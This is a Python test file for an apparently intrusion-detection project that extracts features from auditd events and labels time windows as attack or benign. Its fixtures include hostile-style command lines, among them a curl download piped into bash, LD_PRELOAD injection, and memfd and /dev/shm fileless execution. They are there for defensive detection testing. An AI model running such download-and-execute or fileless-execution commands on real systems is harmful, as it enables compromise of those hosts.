import csv
import inspect
import os
import tempfile
import unittest

from sentinelai import features as ft
from sentinelai import ground_truth as gt
from sentinelai.schema import Event, make_event_id
from tests.test_ground_truth import E1, E2, build_fixture


def ev(exe, cmdline=None, argv=None, syscall="execve", paths=None, key="fileless_exec", n=[0]):
    n[0] += 1
    raw = f"r/audit.log:audit(1.000:{n[0]})"
    return Event(event_id=make_event_id("auditd", "r", raw), run_id="r", source="auditd", ts_ns=10**9 * n[0],
                 raw_ref=raw, pid=n[0], ppid=1, exe=exe, cmdline=cmdline, syscall=syscall, audit_key=key,
                 extra={"execve_argv": argv, "paths": paths or []})


class TestEventFlags(unittest.TestCase):
    def test_memfd_exec(self):
        f = ft.event_flags(ev("/memfd:falco_benign_memfd (deleted)", "falco_memfd_py memfd_r1_1792519424",
                              ["falco_memfd_py", "memfd_r1_1792519424"], "execveat"))
        self.assertEqual((f["exe_memfd"], f["exe_deleted"], f["argv0_mismatch"], f["exe_nonstd"]), (1, 1, 1, 0))

    def test_download_pipe(self):
        cmd = 'bash -c set -o pipefail; curl -fsS "http://srv:8000/test.sh#curl_r1_1792519500" | bash _ x'
        f = ft.event_flags(ev("/usr/bin/bash", cmd, ["bash", "-c", "set -o pipefail; curl ... | bash"]))
        self.assertEqual((f["cmd_pipe"], f["cmd_pipe_to_shell"], f["cmd_url"], f["interp_inline"]), (1, 1, 1, 1))

    def test_stdin_procfd_preload_shm(self):
        self.assertEqual(ft.event_flags(ev("/usr/local/bin/python3", "python3 -", ["python3", "-"]))["interp_stdin"], 1)
        f = ft.event_flags(ev("/usr/bin/echo", "/proc/self/fd/3 x", ["/proc/self/fd/3", "x"]))
        self.assertEqual((f["exe_procfd"], f["argv0_mismatch"]), (1, 1))
        f = ft.event_flags(ev("/usr/bin/echo", "falco_procfd_test X", ["falco_procfd_test", "X"],
                              paths=[{"name": "/proc/self/fd/3"}]))
        self.assertEqual(f["exe_procfd"], 1)                      # only visible in PATH records
        f = ft.event_flags(ev("/usr/bin/env", "env LD_PRELOAD=/x.so /bin/echo", ["env", "LD_PRELOAD=/x.so", "/bin/echo"]))
        self.assertEqual(f["cmd_ld_preload"], 1)
        f = ft.event_flags(ev("/dev/shm/falco_shm_test", "falco_shm_test x", ["falco_shm_test", "x"]))
        self.assertEqual((f["exe_devshm"], f["exe_nonstd"]), (1, 1))

    def test_plain_benign_is_all_zero(self):
        f = ft.event_flags(ev("/usr/bin/true", "true", ["true"]))
        self.assertEqual(sum(f.values()), 0)

    def test_token_invariance(self):
        a = ft.event_flags(ev("/memfd:x (deleted)", "x memfd_r1_1792519424", ["x", "memfd_r1_1792519424"], "execveat"))
        b = ft.event_flags(ev("/memfd:x (deleted)", "x memfd_r9_1700000000", ["x", "memfd_r9_1700000000"], "execveat"))
        self.assertEqual(a, b)


class TestLeakageGuards(unittest.TestCase):
    def test_feature_names_have_no_identity_or_label(self):
        bad = {"run", "cid", "container", "id", "token", "label", "trial", "technique", "ts", "time",
               "falco", "y", "window"}
        for k in ft.FEATURES:
            self.assertFalse(bad & set(k.split("_")), k)

    def test_feature_function_never_sees_labels(self):
        params = inspect.signature(ft.window_features).parameters
        self.assertFalse({"labels", "trial_meta", "ev_label"} & set(params))
        self.assertNotIn("events", inspect.signature(ft.window_label).parameters)


class TestWindowLabel(unittest.TestCase):
    meta = {"t1": {"tech_id": "T1", "family": "memfd", "novelty": "known"}}

    def test_precedence(self):
        L = ft.window_label([("benign", "", "e1_background"), ("attack", "t1", "")], self.meta)
        self.assertEqual((L["label"], L["y"], L["eval_include"], L["attack_fraction"], L["tech_ids"]),
                         ("attack", 1, True, 0.5, "T1"))
        L = ft.window_label([("benign", "", "e1_background"), ("attempted_blocked", "t2", "")], self.meta)
        self.assertEqual((L["label"], L["eval_include"]), ("attempted_blocked", False))
        L = ft.window_label([("unlabeled", "", "")], self.meta)
        self.assertEqual((L["label"], L["eval_include"]), ("unlabeled", False))
        L = ft.window_label([("benign", "", "e8_background"), ("out_of_family", "t3", "")], self.meta)
        self.assertEqual((L["label"], L["eval_include"]), ("out_of_family", False))
        L = ft.window_label([("attempted_failed", "t4", "")], self.meta)
        self.assertEqual((L["label"], L["eval_include"]), ("unlabeled", False))   # never a negative
        L = ft.window_label([("benign", "x", "e2_workload")], self.meta)
        self.assertEqual((L["label"], L["y"], L["negative_sources"]), ("benign", 0, "e2_workload"))


class TestEndToEnd(unittest.TestCase):
    def test_build(self):
        with tempfile.TemporaryDirectory() as d:
            res, cfg, out, eid = build_fixture(d)
            gt.build(res, os.path.join(cfg, "catalog.csv"), os.path.join(cfg, "families.csv"),
                     os.path.join(cfg, "novelty.csv"), os.path.join(out, "a.jsonl"),
                     os.path.join(out, "tl"), os.path.join(out, "gt"))
            runs = []
            for k in ("f1", "f2"):
                ft.build(os.path.join(out, "a.jsonl"), os.path.join(out, "tl"), os.path.join(out, "gt"),
                         os.path.join(out, k))
                with open(os.path.join(out, k, "windows.csv")) as fh:
                    runs.append(fh.read())
            self.assertEqual(runs[0], runs[1])                  # deterministic
            with open(os.path.join(out, "f1", "windows.csv")) as fh:
                rows = list(csv.DictReader(fh))
            with open(os.path.join(out, "f1", "window_events.tsv")) as fh:
                next(fh)
                win_of = dict(reversed(l.rstrip("\n").split("\t")) for l in fh)
            by_id = {r["window_id"]: r for r in rows}
            self.assertTrue(all(r["scope"].startswith("container") for r in rows))
            # host events (harness, shm_host) never enter a window
            self.assertNotIn(eid[(E1, "cp /bin/echo /dev/shm/x")], win_of)
            self.assertNotIn(eid[(E1, "docker exec t python3 -c ... memfd_r1_1792519424")], win_of)

            def row_of(run, cmd_prefix):
                e = next(v for (r, k), v in eid.items() if r == run and k and k.startswith(cmd_prefix))
                return by_id[win_of[e]]
            atk = row_of(E1, "python3 -c")
            self.assertEqual((atk["label"], atk["y"], atk["tech_ids"]), ("attack", "1", "T1"))
            self.assertEqual(by_id[win_of[eid[(E1, "python3 -")]]]["label"], "attack")
            # shm_ctr (t=20.3) shares the 15 s bucket [16 s, 31 s) with e4_python_stdin (t=30.3):
            # attack wins over attempted_blocked in a mixed window
            mixed = row_of(E1, "bash -c cp")
            self.assertEqual((mixed["label"], mixed["eval_include"]), ("attack", "True"))
            self.assertEqual(mixed["window_id"], win_of[eid[(E1, "python3 -")]])
            bg = row_of(E1, "sleep infinity")
            self.assertEqual((bg["label"], bg["negative_sources"]), ("benign", "e1_background"))
            wl = row_of(E2, "python3 app.py")
            self.assertEqual((wl["label"], wl["negative_sources"]), ("benign", "e2_workload"))
            self.assertEqual(wl["f_interp_inline"], "0")
            self.assertEqual(int(wl["f_n_events"]), 1)
            # mixed window [16 s, 31 s): two incidents 10 s apart -> per-incident span stays 0
            self.assertEqual(float(mixed["f_max_incident_span_s"]), 0.0)
            self.assertEqual(int(mixed["f_n_incidents"]), 2)


if __name__ == "__main__":
    unittest.main()
